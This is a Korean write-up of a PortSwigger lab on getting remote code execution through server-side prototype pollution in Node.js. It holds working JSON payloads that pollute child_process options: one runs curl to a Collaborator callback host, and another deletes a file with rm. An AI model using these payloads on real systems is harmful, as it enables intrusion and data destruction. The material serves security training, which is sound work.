# 서버 측 프로토타입 오염을 통한 원격 코드 실행

- 원문: [Lab](https://portswigger.net/web-security/prototype-pollution/server-side/lab-remote-code-execution-via-server-side-prototype-pollution)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

서버 측 프로토타입 오염으로 RCE.

## 풀이

주소 변경 JSON에 `__proto__`를 주입해 서버 측 프로토타입을 오염시키고, 관리자 유지보수 작업이 호출하는 `child_process`의 옵션을 오염시켜 RCE로 연결한다.

1. `POST /my-account/change-address`(JSON)를 Repeater로. 폴루션 소스 확인 — `json spaces`로 응답 들여쓰기가 바뀌면 성공:

```
"__proto__": { "json spaces": 10 }
```

2. 관리자 패널의 "유지보수 작업"이 백그라운드로 node `child_process`를 띄움을 확인. `execSync` 옵션을 오염시켜 Collaborator로 콜백(RCE 확인):

```
"__proto__": {
  "shell": "vim",
  "input": ":! curl https://YOUR-COLLABORATOR-ID.oastify.com\n"
}
```

작업 실행 후 Collaborator 상호작용 수신 → RCE.
3. 명령을 실제 목표로 바꿔 `rm /home/carlos/morale.txt` 등을 실행한다:

```
"input": ":! rm /home/carlos/morale.txt\n"
```

## 포인트

- 서버 측 프로토타입 폴루션으로 `child_process` 생성 옵션(`shell`/`input`)을 오염 → 관리자가 트리거하는 기능에서 RCE.
- 명령 실행 싱크는 관리자 동작 때만 호출되므로, 오염 후 관리자 작업을 유발해야 한다.
